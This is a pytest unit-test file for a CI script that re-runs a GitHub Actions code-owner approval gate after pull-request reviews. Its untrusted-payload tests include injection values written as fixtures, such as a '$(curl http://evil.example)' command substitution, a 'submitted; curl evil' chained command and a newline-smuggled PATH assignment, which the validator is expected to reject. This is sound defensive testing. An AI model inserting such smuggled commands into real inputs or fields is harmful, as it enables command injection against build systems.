#
# Copyright (c) 2026 vLLM Ascend contributors.
# Licensed under the Apache License, Version 2.0.
#
"""Unit tests for .github/workflows/scripts/refresh_ci_gate.py."""

import base64
import json
import subprocess
import urllib.error
from pathlib import Path

import pytest
import refresh_ci_gate as rerun  # noqa: E402  (path set in conftest.py)
import regex as re
import yaml

# Any label outside pr_test.yaml's run-enabling allowlist
# (ci-run, ready-precise, main2main, skip_ci) yields an
# "E2E (ignored label): <name>" run. The name itself is irrelevant to the
# prefix filter under test, so use a neutral one here.
IGNORED_LABEL_RUN_TITLE = "E2E (ignored label): some-unrelated-label"

# A full 40-hex commit SHA, like the workflow_run event's head_sha the bot
# passes as the trusted HEAD_SHA.
SHA = "abc123" + "0" * 34

# The relay's payload file in the exact 7-field shape pr_refresh_ci_gate.yaml
# ships. Kept complete so the legacy artifact contract stays pinned even
# though the script now consumes only three of the fields.
DEFAULT_PAYLOAD = {
    "head_sha": SHA,
    "review_state": "approved",
    "review_action": "submitted",
    "reviewer": "alice",
    "pr_number": "1",
    "pr_author": "yangqi",
    "base_ref": "main",
}


def write_payload(tmp_path, monkeypatch, payload=None, **overrides):
    """(Re-)write the payload file. The fixture ships the default shape;
    individual tests override single fields (or replace the whole payload)."""
    data = dict(DEFAULT_PAYLOAD if payload is None else payload)
    data.update(overrides)
    path = tmp_path / "payload.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    monkeypatch.setenv("PAYLOAD_FILE", str(path))
    return path


class _Response:
    """Minimal context-manager response for the urllib call sites."""

    def __init__(self, data):
        self._data = data
        self.headers = {}
        # POST callers (e.g. the legacy /ignore-owner rerun heredoc) read the
        # status off the response like the real urllib client does.
        self.status = 201

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def read(self):
        return self._data


class _FakeGitHub:
    """In-memory GitHub API for the rerun call sites.

    ``post_status`` maps a rerun endpoint kind ("failed-jobs", "job-rerun",
    "run-rerun") to an HTTP status; the default 201 succeeds. POSTs are
    recorded in ``self.posts`` as (kind, url). ``files``/``codeowners``/
    ``head_sha`` back the ownership-filter endpoints; ``contents_status``
    simulates CODEOWNERS fetch failures.
    """

    def __init__(
        self,
        runs=(),
        jobs_by_run=None,
        post_status=None,
        files=None,
        codeowners="/vllm_ascend/quantization @alice\n",
        head_sha=SHA,
        matching_prs=(1,),
        pr_author="yangqi",
        base_ref="main",
        contents_status=None,
    ):
        self.runs = list(runs)
        self.jobs_by_run = jobs_by_run or {}
        self.post_status = post_status or {}
        self.files = files if files is not None else ["vllm_ascend/quantization/moe.py"]
        self.codeowners = codeowners
        self.head_sha = head_sha
        self.matching_prs = matching_prs
        self.pr_author = pr_author
        self.base_ref = base_ref
        self.contents_status = contents_status
        self.posts = []

    def _respond(self, obj):
        return _Response(json.dumps(obj).encode())

    def _kind(self, url):
        if "rerun-failed-jobs" in url:
            return "failed-jobs"
        if "/actions/jobs/" in url and url.rstrip("/").endswith("/rerun"):
            return "job-rerun"
        return "run-rerun"

    def install(self, monkeypatch):
        fake = self

        def urlopen(req, **_kw):
            url = req if isinstance(req, str) else req.full_url
            if url == "https://api.github.com/graphql":
                variables = json.loads(req.data)["variables"]
                page = int(variables.pop("after", "0"))
                assert variables == {"owner": "o", "repo": "r", "branch": "fix/feature"}
                nodes = [
                    {
                        "number": number,
                        "headRefOid": fake.head_sha,
                        "author": {"login": fake.pr_author},
                        "baseRefName": fake.base_ref,
                    }
                    for number in fake.matching_prs[page : page + 1]
                ]
                info = {"hasNextPage": len(fake.matching_prs) > page + 1, "endCursor": str(page + 1)}
                pulls = {"nodes": nodes, "pageInfo": info}
                return fake._respond({"data": {"repository": {"pullRequests": pulls}}})
            if not isinstance(req, str) and req.get_method() == "POST":
                kind = fake._kind(url)
                fake.posts.append((kind, url))
                status = fake.post_status.get(kind, 201)
                if status != 201:
                    raise urllib.error.HTTPError(url, status, "error", None, None)
                return _Response(b"")
            if "/actions/runs?head_sha=" in url:
                return fake._respond({"workflow_runs": fake.runs})
            for run_id, jobs in fake.jobs_by_run.items():
                if f"/actions/runs/{run_id}/jobs" in url:
                    return fake._respond({"jobs": jobs})
            if "/contents/.github/CODEOWNERS" in url:
                if fake.contents_status:
                    raise urllib.error.HTTPError(url, fake.contents_status, "error", None, None)
                payload = base64.b64encode(fake.codeowners.encode()).decode()
                return fake._respond({"content": payload})
            if "/pulls/1/files" in url:
                return fake._respond([{"filename": path} for path in fake.files])
            return fake._respond({})

        monkeypatch.setattr(urllib.request, "urlopen", urlopen)


@pytest.fixture
def rerun_env(monkeypatch, tmp_path):
    # Only GitHub-generated context arrives as environment variables now:
    # the head SHA and branch of the triggering run. Everything review-
    # related travels in the payload file (see write_payload).
    for key, value in [
        ("GITHUB_REPOSITORY", "o/r"),
        ("HEAD_SHA", SHA),
        ("HEAD_BRANCH", "fix/feature"),
        ("GH_TOKEN", "t0ken"),
    ]:
        monkeypatch.setenv(key, value)
    monkeypatch.setenv("RUNNER_TEMP", str(tmp_path))
    # Payload review_state/review_action use the real event payload casing
    # (lowercase) on purpose: main() must normalize before comparing against
    # the uppercase REST API states.
    write_payload(tmp_path, monkeypatch)
    return tmp_path


def job(name, conclusion):
    return {"name": name, "conclusion": conclusion, "id": 9000}


def green_jobs():
    return [
        job("pre-commit", "success"),
        job("select-tests", "skipped"),
        job("cpu-ut (vllm@x) / cpu-ut card-1", "success"),
        job("run-selected-tests (vllm@x) / a2-1 card-part", "skipped"),
    ]


def owner_blocked_jobs():
    # The pull_request run failed while the owner approval was still missing.
    # The CODEOWNERS gate lives inside ci-gate, so the gate-only failure
    # surfaces as a single ci-gate failure. This is the rescue case.
    return green_jobs() + [job("ci-gate", "failure")]


def run(conclusion="failure", run_id=100, status="completed"):
    return {
        "id": run_id,
        "name": "[CI] Fix a regression",
        "path": ".github/workflows/pr_test.yaml",
        "event": "pull_request",
        "status": status,
        "conclusion": conclusion,
        "created_at": "2026-11-17T00:00:00Z",
        "head_sha": SHA,
        "jobs_url": f"https://api.github.com/repos/o/r/actions/runs/{run_id}/jobs",
    }


def workflow_step_run(filename, step_id):
    # The workflow files live next to scripts/, one level above this test dir.
    workflow = yaml.safe_load((Path(__file__).resolve().parents[2] / filename).read_text())
    return next(
        step["run"] for job in workflow["jobs"].values() for step in job.get("steps", []) if step.get("id") == step_id
    )


def workflow_jq(filename, step_id, variable):
    script = workflow_step_run(filename, step_id)

    def assignment(name):
        match = re.search(
            rf"^\s*{name}=\$\((?:printf|echo)\b.*?\|\s*jq(?:\s+-\w+)*\s+'(.*?)'\)",
            script,
            re.MULTILINE | re.DOTALL,
        )
        assert match is not None, name
        return match.group(1)

    program = assignment(variable)
    if filename == "pr_run_command.yml":
        program = f"({assignment('RUNS')}) | ({program})"
    return program


def workflow_legacy_python(filename, step_id):
    """Return the Python program of a step written as a ``python3 - <<'PY'`` heredoc."""
    lines = workflow_step_run(filename, step_id).splitlines()
    assert lines[0].startswith("python3 - <<'PY'")
    assert lines[-1] == "PY"
    return "\n".join(lines[1:-1])


@pytest.mark.parametrize(
    "filename,step_id,variable,status,expected",
    [
        ("pr_run_command.yml", "inflight", "ACTIVE", "in_progress", "1"),
        ("pr_run_command.yml", "inflight", "AWAITING", "action_required", "1"),
        ("pr_run_command.yml", "inflight", "LAST_CONCLUSION", "completed", "failure"),
    ],
)
def test_command_selectors_identify_runs_by_path(filename, step_id, variable, status, expected):
    old = run(conclusion="success")
    old["name"] = "[CI] Previous title"
    current = run(run_id=200, status=status)
    current.update(name="[CI] Current title", created_at="2026-11-18T00:00:00Z", updated_at="2026-11-18T00:00:00Z")
    ignored = run(conclusion="skipped", run_id=300)
    ignored.update(
        name=IGNORED_LABEL_RUN_TITLE,
        display_title=IGNORED_LABEL_RUN_TITLE,
        created_at="2026-11-19T00:00:00Z",
        updated_at="2026-11-19T00:00:00Z",
    )
    result = subprocess.run(
        ["jq", "-r", workflow_jq(filename, step_id, variable)],
        input=json.dumps({"workflow_runs": [old, current, ignored]}),
        capture_output=True,
        text=True,
        check=True,
    )
    if variable == "RUN":
        assert json.loads(result.stdout) == json.loads(expected)
    else:
        assert result.stdout.strip() == expected


def test_ignore_owner_legacy_rerun_selects_latest_matching_run(monkeypatch, capsys):
    # The legacy /ignore-owner path (PRs against base branches that predate
    # bot_ci_gate_status.yaml; the workflow file itself always runs from the
    # default branch) picks its rerun target with an inline Python heredoc,
    # not jq. Judge it on the same fixtures as the jq selectors: the
    # ignored-label run is skipped and the newest remaining run is re-run by
    # its ci-gate job.
    for key, value in [("GITHUB_TOKEN", "t0ken"), ("PR_SHA", SHA), ("PR_NUMBER", "42"), ("REPO", "o/r")]:
        monkeypatch.setenv(key, value)
    old = run(conclusion="success")
    old["name"] = "[CI] Previous title"
    current = run(run_id=200)
    current.update(name="[CI] Current title", created_at="2026-11-18T00:00:00Z", updated_at="2026-11-18T00:00:00Z")
    ignored = run(conclusion="skipped", run_id=300)
    ignored.update(
        name=IGNORED_LABEL_RUN_TITLE,
        display_title=IGNORED_LABEL_RUN_TITLE,
        created_at="2026-11-19T00:00:00Z",
        updated_at="2026-11-19T00:00:00Z",
    )
    fake = _FakeGitHub(runs=[old, current, ignored], jobs_by_run={200: [job("ci-gate", "failure")]})
    fake.install(monkeypatch)
    # PR_NUMBER=42 sidesteps _FakeGitHub's /pulls/1/files branch; the {}
    # fallthrough leaves the head sha empty, which skips the stale-head exit.
    exec(workflow_legacy_python("pr_ignore_owner_command.yml", "rerun"), {})  # noqa: S102 - fixtures only
    assert "state=rerun_started" in capsys.readouterr().out
    assert fake.posts == [("job-rerun", "https://api.github.com/repos/o/r/actions/jobs/9000/rerun")]


def assert_refused(rerun_env, exit_code, substring):
    assert exit_code == 1
    reason = (rerun_env / "ci_gate_failure_reason.txt").read_text(encoding="utf-8")
    assert substring in reason


class TestApprovedReview:
    def test_newer_ignored_label_run_does_not_hide_failed_gate(self, rerun_env, monkeypatch):
        ignored = run(conclusion="success", run_id=101)
        ignored.update(display_title=IGNORED_LABEL_RUN_TITLE, created_at="2026-11-18T00:00:00Z")
        fake = _FakeGitHub(runs=[run(), ignored], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == [("failed-jobs", "https://api.github.com/repos/o/r/actions/runs/100/rerun-failed-jobs")]

    def test_only_ignored_label_run_does_not_count_as_ci(self, rerun_env, monkeypatch):
        ignored = run(conclusion="success")
        ignored["display_title"] = IGNORED_LABEL_RUN_TITLE
        fake = _FakeGitHub(runs=[ignored])
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []
        assert "no E2E run for" in (rerun_env / "ci_gate_failure_reason.txt").read_text(encoding="utf-8")

    def test_mixed_case_review_state_is_normalized(self, rerun_env, monkeypatch):
        # Real payloads are lowercase ("approved"); the script must normalize
        # before comparing against the uppercase REST API states.
        write_payload(rerun_env, monkeypatch, review_state="Approved")
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["failed-jobs"]

    def test_failed_owner_gate_is_rerun(self, rerun_env, monkeypatch):
        # The #22106 rescue: only the owner gate and its ci-gate dependent
        # failed, so re-running them turns the required check green in place.
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["failed-jobs"]

    def test_green_run_is_untouched(self, rerun_env, monkeypatch):
        jobs = green_jobs() + [job("ci-gate", "success")]
        fake = _FakeGitHub(runs=[run(conclusion="success")], jobs_by_run={100: jobs})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_in_flight_run_is_noop(self, rerun_env, monkeypatch):
        # No waiting: the CODEOWNERS gate lives inside ci-gate, which runs
        # last in the workflow, so a review submitted mid-CI is judged when
        # the run finishes. The refresh job must stay fast.
        fake = _FakeGitHub(runs=[run(status="in_progress")], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_code_failure_is_not_rerun(self, rerun_env, monkeypatch):
        jobs = green_jobs()[:0] + [
            job("pre-commit", "failure"),
            job("select-tests", "skipped"),
            job("ci-gate", "failure"),
        ]
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: jobs})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_npu_test_failure_is_not_rerun(self, rerun_env, monkeypatch):
        # Re-running expensive NPU jobs for the same verdict is churn.
        jobs = green_jobs()[:3] + [
            job("run-selected-tests (vllm@x) / a2-1 card-part", "failure"),
            job("ci-gate", "failure"),
        ]
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: jobs})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_rerun_conflict_is_tolerated(self, rerun_env, monkeypatch):
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()}, post_status={"failed-jobs": 409})
        fake.install(monkeypatch)
        assert rerun.main() == 0

    def test_rerun_api_error_fails(self, rerun_env, monkeypatch):
        outputs = rerun_env / "outputs"
        monkeypatch.setenv("GITHUB_OUTPUT", str(outputs))
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()}, post_status={"failed-jobs": 500})
        fake.install(monkeypatch)
        assert_refused(rerun_env, rerun.main(), "Re-run it manually")
        assert "needs_comment=true" in outputs.read_text()

    def test_no_run_is_a_notice_not_a_failure(self, rerun_env, monkeypatch, capsys):
        # Review on a commit pushed without /run: expected flow, not a
        # malfunction. The run must stay green (exit 0, ::notice::) with the
        # fix carried only by the reason file the workflow ships to the PR
        # comment bot - a red run here reads as "the CI is broken" (the
        # motivating noise case).
        fake = _FakeGitHub(runs=[])
        fake.install(monkeypatch)
        assert rerun.main() == 0
        reason = (rerun_env / "ci_gate_failure_reason.txt").read_text(encoding="utf-8")
        assert "no E2E run for" in reason
        assert "/run" in reason
        assert "::notice::" in capsys.readouterr().out
        assert "::error::" not in capsys.readouterr().out

    def test_no_run_emits_step_outputs_for_the_comment_bot(self, rerun_env, monkeypatch):
        # The workflow's Package/Upload steps gate on these outputs to ship
        # the reason file even though the script exits 0.
        outputs = rerun_env / "github_output.txt"
        monkeypatch.setenv("GITHUB_OUTPUT", str(outputs))
        fake = _FakeGitHub(runs=[])
        fake.install(monkeypatch)
        assert rerun.main() == 0
        content = outputs.read_text(encoding="utf-8")
        assert "needs_comment=true" in content
        assert "gate_verdict=no-ci" in content
        # The identifying facts the workflow's Package gate result step
        # needs, emitted from the trusted event context (never from the
        # payload).
        assert "pr_number=1" in content
        assert f"head_sha={SHA}" in content


class TestVetoReview:
    def test_changes_requested_on_green_run_reruns_owner_job(self, rerun_env, monkeypatch):
        # A veto after everything went green must re-arm the gate: re-run the
        # owner job (plus its ci-gate dependent) without touching UT/E2E.
        write_payload(rerun_env, monkeypatch, review_state="CHANGES_REQUESTED")
        jobs = green_jobs() + [job("ci-gate", "success")]
        fake = _FakeGitHub(runs=[run(conclusion="success")], jobs_by_run={100: jobs})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["job-rerun"]

    def test_job_rerun_failure_falls_back_to_full_rerun(self, rerun_env, monkeypatch):
        write_payload(rerun_env, monkeypatch, review_state="CHANGES_REQUESTED")
        jobs = green_jobs() + [job("ci-gate", "success")]
        fake = _FakeGitHub(runs=[run(conclusion="success")], jobs_by_run={100: jobs}, post_status={"job-rerun": 422})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["job-rerun", "run-rerun"]

    def test_dismissed_review_reruns_owner_job(self, rerun_env, monkeypatch):
        write_payload(rerun_env, monkeypatch, review_action="dismissed", review_state="APPROVED")
        jobs = green_jobs() + [job("ci-gate", "success")]
        fake = _FakeGitHub(runs=[run(conclusion="success")], jobs_by_run={100: jobs})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["job-rerun"]

    def test_changes_requested_on_failed_run_reruns_failed_jobs(self, rerun_env, monkeypatch):
        write_payload(rerun_env, monkeypatch, review_state="CHANGES_REQUESTED")
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["failed-jobs"]


class TestOwnershipFilter:
    def test_non_owner_review_is_noop(self, rerun_env, monkeypatch):
        # Reviews from people outside the changed files' owner pool can never
        # move the gate; widely-commented PRs must not churn the rerun.
        write_payload(rerun_env, monkeypatch, reviewer="randomguy")
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_author_review_is_noop_even_when_author_is_owner(self, rerun_env, monkeypatch):
        # The gate never counts the PR author's own review, so theirs must
        # not fire a re-run even when they own the files. The author comes
        # from the API (the fake's PR user login), not from the payload.
        write_payload(rerun_env, monkeypatch, reviewer="yangqi", pr_author="innocent-bystander")
        fake = _FakeGitHub(
            runs=[run()],
            jobs_by_run={100: owner_blocked_jobs()},
            codeowners="/vllm_ascend/quantization @alice @yangqi\n",
        )
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_codeowners_fetch_failure_fails_open(self, rerun_env, monkeypatch):
        # A re-run is harmless; a wrongly suppressed rescue is not. If
        # ownership cannot be determined, proceed.
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()}, contents_status=500)
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["failed-jobs"]

    def test_push_while_waiting_skips_rerun(self, rerun_env, monkeypatch):
        # A push that lands while waiting re-runs everything on the new head;
        # re-running the stale head would only churn runners.
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()}, head_sha="b" * 40)
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []


class TestNoopsAndErrors:
    def test_commented_review_is_noop(self, rerun_env, monkeypatch):
        write_payload(rerun_env, monkeypatch, review_state="COMMENTED")
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    # The old test_no_ci_run_fails is gone: a review on a commit with no CI
    # run is now a green notice (see TestApprovedReview), not a red failure.


class TestHelpers:
    @pytest.mark.parametrize("name", ["E2E", "E2E: Fix a regression", "[CI] Fix a regression"])
    def test_latest_run_uses_workflow_path_instead_of_run_name(self, monkeypatch, name):
        eligible = run()
        eligible["name"] = name
        other = run(run_id=101)
        other.update(name="E2E", path=".github/workflows/other.yaml", created_at="2026-11-18T00:00:00Z")
        _FakeGitHub(runs=[eligible, other]).install(monkeypatch)
        assert rerun.latest_pull_request_run("o/r", "t0ken", "abc123") == eligible

    @pytest.mark.parametrize("status", ["queued", "in_progress", "completed", "action_required"])
    def test_latest_pull_request_run_ignores_unrelated_labels(self, monkeypatch, status):
        eligible = run()
        ignored = run(run_id=101, status=status)
        ignored.update(display_title=IGNORED_LABEL_RUN_TITLE, created_at="2026-11-18T00:00:00Z")
        _FakeGitHub(runs=[eligible, ignored]).install(monkeypatch)
        assert rerun.latest_pull_request_run("o/r", "t0ken", "abc123") == eligible

    @pytest.mark.parametrize(
        "name,expected",
        [
            ("pre-commit", True),
            ("select-tests", True),
            ("cpu-ut (vllm@x) / cpu-ut card-1", True),
            ("cpu-ut (vllm@x) / upload-coverage-to-obs", False),
            ("run-selected-tests (vllm@x) / a2-1 card-part", True),
            ("run-selected-tests-upstream (vllm@x) / e2e-upstream_pr", False),
            ("ci-gate", False),
        ],
    )
    def test_is_gate_job(self, name, expected):
        assert rerun.is_gate_job(name) is expected

    def test_owner_gate_blocked_requires_gate_failure(self):
        # A green run is not blocked, no matter what else happened.
        jobs = green_jobs() + [job("ci-gate", "success")]
        assert rerun.owner_gate_blocked(jobs) is False

    def test_owner_gate_blocked_on_gate_only_failure(self):
        # The CODEOWNERS gate lives inside ci-gate: its red check with every
        # code/test job green is exactly the rescue case.
        jobs = green_jobs() + [job("ci-gate", "failure")]
        assert rerun.owner_gate_blocked(jobs) is True

    def test_owner_gate_blocked_rejects_code_failure(self):
        jobs = green_jobs() + [job("pre-commit", "failure"), job("ci-gate", "failure")]
        assert rerun.owner_gate_blocked(jobs) is False

    def test_owner_gate_blocked_requires_ci_gate_job(self):
        # A run without a ci-gate job (e.g. an older workflow shape) must
        # never be re-run blindly.
        assert rerun.owner_gate_blocked(green_jobs()) is False


class TestPrResolution:
    @pytest.mark.parametrize("number", ["1", 1])
    def test_review_on_fork_branch_reruns_gate(self, rerun_env, monkeypatch, number):
        write_payload(rerun_env, monkeypatch, pr_number=number)
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["failed-jobs"]

    @pytest.mark.parametrize("matches", [(), (1, 2)])
    def test_no_unique_open_pr_skips_rerun(self, rerun_env, monkeypatch, matches):
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()}, matching_prs=matches)
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_review_file_survives_checkout(self):
        path = Path(__file__).resolve().parents[2] / "bot_ci_gate_refresh.yaml"
        steps = yaml.safe_load(path.read_text())["jobs"]["rerun-gate-jobs"]["steps"]
        download = next(step for step in steps if "download-artifact" in step.get("uses", ""))
        rerun_step = next(step for step in steps if step.get("id") == "rerun")
        directory = download["with"]["path"]
        assert directory.startswith("${{ runner.temp }}/")
        assert rerun_step["env"]["PAYLOAD_FILE"] == f"{directory}/payload.json"

    def test_unresolvable_pr_number_fails_closed(self, monkeypatch, tmp_path, capsys):
        monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
        monkeypatch.setenv("GH_TOKEN", "t0ken")
        monkeypatch.setenv("HEAD_SHA", SHA)
        monkeypatch.setenv("HEAD_BRANCH", "not-a-pull-ref")
        monkeypatch.setenv("RUNNER_TEMP", str(tmp_path))

        def not_found(_req, **_kw):
            raise urllib.error.HTTPError("url", 404, "not found", None, None)

        monkeypatch.setattr(urllib.request, "urlopen", not_found)
        assert rerun.main() == 1
        assert "::error::" in capsys.readouterr().out

    def test_malformed_event_head_sha_fails_closed(self, monkeypatch, tmp_path, capsys):
        # Not a full 40-hex SHA: trusted input is broken, which is infra
        # breakage.
        monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
        monkeypatch.setenv("GH_TOKEN", "t0ken")
        monkeypatch.setenv("HEAD_SHA", "abc123")
        monkeypatch.setenv("HEAD_BRANCH", "fix/feature")
        monkeypatch.setenv("RUNNER_TEMP", str(tmp_path))
        assert rerun.main() == 1
        assert "::error::" in capsys.readouterr().out


class TestUntrustedPayload:
    """Every payload validation refusal must end as a green no-op: an
    unclassifiable review fires no re-run."""

    @pytest.mark.parametrize(
        "field,value",
        [
            # A login value containing a newline.
            ("reviewer", "alice\nPATH=/tmp/evil"),
            ("reviewer", "alice evil"),
            ("reviewer", "$(curl http://evil.example)"),
            ("reviewer", "a" * 40),
            ("reviewer", ""),
            ("review_state", "hacked"),
            ("review_state", ""),
            ("review_action", "submitted; curl evil"),
            ("review_action", ""),
        ],
    )
    def test_invalid_field_is_a_green_noop(self, rerun_env, monkeypatch, field, value, capsys):
        write_payload(rerun_env, monkeypatch, **{field: value})
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []
        assert "::notice::" in capsys.readouterr().out

    def test_missing_payload_file_is_a_green_noop(self, rerun_env, monkeypatch, capsys):
        monkeypatch.setenv("PAYLOAD_FILE", str(rerun_env / "absent" / "payload.json"))
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []
        assert "::notice::" in capsys.readouterr().out

    def test_oversized_payload_is_a_green_noop(self, rerun_env, monkeypatch):
        # A fork PR controls the relay that uploads this artifact; without a
        # cap the parse could exhaust the small shared runner's memory.
        path = rerun_env / "payload.json"
        path.write_text("{" + "a" * 70000, encoding="utf-8")
        monkeypatch.setenv("PAYLOAD_FILE", str(path))
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    @pytest.mark.parametrize(
        "raw",
        [
            "{not json",  # invalid JSON
            "[]",  # not an object
        ],
    )
    def test_unparsable_payload_is_a_green_noop(self, rerun_env, monkeypatch, raw):
        path = rerun_env / "payload.json"
        path.write_text(raw, encoding="utf-8")
        monkeypatch.setenv("PAYLOAD_FILE", str(path))
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_payload_for_another_commit_is_skipped(self, rerun_env, monkeypatch):
        # Cross-checked against the trusted workflow_run event context.
        write_payload(rerun_env, monkeypatch, head_sha="b" * 40)
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_payload_for_another_pr_is_skipped(self, rerun_env, monkeypatch):
        write_payload(rerun_env, monkeypatch, pr_number=42)
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_payload_with_boolean_pr_number_is_skipped(self, rerun_env, monkeypatch):
        # JSON true compares equal to 1 in Python; the type check must
        # reject it before the value comparison.
        write_payload(rerun_env, monkeypatch, pr_number=True)
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert fake.posts == []

    def test_unknown_payload_keys_are_ignored(self, rerun_env, monkeypatch):
        # Forward compatibility: fields the script does not consume must not
        # matter either way.
        write_payload(rerun_env, monkeypatch, unexpected={"nested": "junk"})
        fake = _FakeGitHub(runs=[run()], jobs_by_run={100: owner_blocked_jobs()})
        fake.install(monkeypatch)
        assert rerun.main() == 0
        assert [kind for kind, _ in fake.posts] == ["failed-jobs"]


class TestGateComment:
    @pytest.mark.parametrize(
        "workflow,associated,override,expected",
        [
            ("E2E", [], {}, "ci-gate failed"),
            ("E2E", [{"number": 1}], {}, "ci-gate failed"),
            ("E2E", [{"number": 2}], {}, None),
            ("E2E", [], {"pr": 2}, None),
            ("E2E", [], {"head_sha": "b" * 40}, None),
            ("CI Gate Refresh", [], {}, "review-triggered ci-gate retrigger failed"),
            ("CI Gate Refresh", [], {"head_sha": "b" * 40}, None),
        ],
    )
    def test_failure_comment(self, monkeypatch, tmp_path, workflow, associated, override, expected):
        refresh = workflow == "CI Gate Refresh"
        trigger = {
            "id": 100,
            "name": workflow,
            "path": ".github/workflows/" + ("bot_ci_gate_refresh.yaml" if refresh else "pr_test.yaml"),
            "event": "workflow_run" if refresh else "pull_request",
            "head_repository": {"id": 10 if refresh else 11},
            "head_branch": "main" if refresh else "fix/feature",
            "head_sha": "c" * 40 if refresh else SHA,
            "pull_requests": associated,
        }
        monkeypatch.chdir(tmp_path)
        event = tmp_path / "event.json"
        event.write_text(json.dumps({"workflow_run": trigger, "repository": {"id": 10}}))
        monkeypatch.setenv("GITHUB_EVENT_PATH", str(event))
        monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")
        monkeypatch.setenv("GH_TOKEN", "dummy")
        monkeypatch.setenv("RUN_URL", "https://github.com/o/r/actions/runs/100")
        result = {"pr": 1, "head_sha": SHA, "conclusion": "failure", "reason": "Missing approval", **override}
        (tmp_path / "result").mkdir()
        (tmp_path / "result/ci-gate-result.json").write_text(json.dumps(result))
        posts = []

        def urlopen(request, **kwargs):
            if "/pulls/" in request.full_url:
                number = int(request.full_url.rsplit("/", 1)[1])
                head = {"sha": SHA, "ref": "fix/feature", "repo": {"id": 10 + number}}
                return _Response(json.dumps({"number": number, "state": "open", "head": head}).encode())
            if request.get_method() == "POST":
                assert request.full_url == "https://api.github.com/repos/o/r/issues/1/comments"
                posts.append(json.loads(request.data)["body"])
            return _Response(b"[]")

        monkeypatch.setattr(urllib.request, "urlopen", urlopen)
        path = Path(__file__).resolve().parents[2] / "bot_ci_gate_comment.yaml"
        steps = yaml.safe_load(path.read_text())["jobs"]["comment"]["steps"]
        script = next(step["run"] for step in steps if "run" in step)
        try:
            exec(compile(script.split("<<'PY'\n")[1].rsplit("\nPY", 1)[0], str(path), "exec"), {})
        except SystemExit as error:
            assert error.code == 0
        if expected is None:
            assert not posts
        else:
            assert len(posts) == 1
            assert expected in posts[0] and result["reason"] in posts[0]
